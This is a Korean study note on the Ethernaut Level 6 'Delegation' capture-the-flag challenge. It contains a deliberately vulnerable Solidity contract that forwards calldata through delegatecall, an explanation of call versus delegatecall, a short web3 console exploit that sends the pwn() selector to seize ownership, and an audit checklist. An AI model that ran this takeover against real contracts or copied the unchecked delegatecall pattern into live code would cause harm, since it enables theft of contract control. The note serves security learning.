# Ethernaut Level 6: Delegation

> 한 줄 요약: **delegatecall은 남의 코드를 "내 storage, 내 msg.sender" 그대로 실행한다. 들어온 데이터를 그대로 delegatecall하면 남의 함수가 내 owner를 덮어쓴다.**

## 목표
Delegation의 owner 되기

## 코드 (핵심)
```solidity
contract Delegate {
    address public owner;                 // slot 0
    function pwn() public { owner = msg.sender; }
}

contract Delegation {
    address public owner;                 // slot 0
    Delegate delegate;                    // slot 1
    fallback() external {
        (bool result,) = address(delegate).delegatecall(msg.data);
        if (result) { this; }             // 아무 일도 안 함 (result 미사용 경고 없애기용)
    }
}
```

## call vs delegatecall
| | `call` | `delegatecall` |
|---|---|---|
| 누구의 코드 | 상대방 | 상대방 |
| 누구의 storage에 쓰나 | 상대방 | **나** |
| 상대 코드 안의 msg.sender | 나(컨트랙트) | **나를 부른 원래 사람** |
- 비유: 친구의 **노트 양식**(1번 칸 = 주인)을 빌려 **내 노트**에 씀.

## 생각 순서
1. Delegation에 `pwn()`이 없다 → `pwn()` selector를 보내면 **fallback**으로 (12/10 "모르는 selector → fallback").
2. fallback이 `msg.data` 그대로 delegatecall → Delegate의 `pwn()` 코드가 **Delegation의 storage**에서 실행.
3. 그때 msg.sender = **나** (delegatecall은 원래 호출자를 유지). 처음엔 Delegation 컨트랙트일 거라 헷갈렸다.
4. `owner`는 두 컨트랙트 모두 slot 0 → Delegation의 owner = 나.
- `this;`는 의미 없는 줄. 결과적으로 **delegatecall 성공 여부를 아무도 확인 안 함**(이것도 지적 대상).

## 풀이 (콘솔)
```js
const data = web3.eth.abi.encodeFunctionSignature("pwn()")
await contract.sendTransaction({ data })            // 안 바뀌면 { data, gas: 100000 }
await contract.owner() === player                   // true → Submit
```

## 감사 체크
- 사용자 입력(`msg.data`)을 그대로 delegatecall하지 않나
- delegatecall 대상 코드와 **storage 배치(변수 순서)가 같은가** → 다르면 엉뚱한 변수를 덮어씀 (프록시 storage 충돌)
- delegatecall 반환값을 확인하나
- 실제 사건: Parity 지갑 (delegatecall로 초기화 함수가 열려 약 3천만 달러)

## 리포트 한 줄
**[H-1] `Delegation::fallback` forwards arbitrary calldata via `delegatecall` to `Delegate`, so anyone can call `pwn()` in Delegation's storage context and take ownership**
